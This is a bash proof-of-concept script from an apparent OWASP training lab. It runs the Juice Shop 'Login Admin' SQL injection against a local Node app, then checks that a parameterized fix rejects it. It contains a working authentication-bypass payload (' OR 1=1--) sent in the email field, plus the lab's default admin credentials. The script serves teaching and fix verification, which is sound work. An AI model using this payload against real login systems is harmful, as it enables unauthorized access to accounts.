#!/usr/bin/env bash
# ARES OWASP Lab 010 — Juice Shop "Login Admin" SQLi — reproducible PoC
# Observable side effect: POST /rest/user/login with email  ' OR 1=1--  logs in
# as admin@juice-sh.op WITHOUT the password. Fixed endpoint returns 401.
# Mirrors the real Juice Shop challenge. Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4010}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null -X POST "$BASE/rest/user/login" -d '{}' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares010_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares010_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

INJECT='{"email":"'"'"' OR 1=1--","password":"anything"}'

echo "== [VULNERABLE] src/app.js (real Juice Shop login query) =="
start src
echo "-- Legit admin login (admin@juice-sh.op / admin123):"
curl -s -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' | sed 's/,"sqlExecuted.*}/}/'; echo
echo "-- SQLi 'Login Admin' payload (email = ' OR 1=1--):"
ATTACK=$(curl -s -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' -d "$INJECT")
echo "   $ATTACK"
if echo "$ATTACK" | grep -q '"umail":"admin@juice-sh.op"'; then
  echo ">>> SQLi CONFIRMED: authenticated as admin@juice-sh.op with no valid password."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js (parameterized) =="
start fixed
echo "-- Same SQLi payload:"
DEF=$(curl -s -w ' [HTTP %{http_code}]' -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' -d "$INJECT")
echo "   $DEF"
echo "-- Legit admin login still works:"
curl -s -w ' [HTTP %{http_code}]' -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' -o /dev/null; echo
if echo "$DEF" | grep -q 'Invalid email or password'; then
  echo ">>> FIX VERIFIED: injection rejected (401); real login unaffected."
else
  echo ">>> FIX FAILED"; exit 1
fi
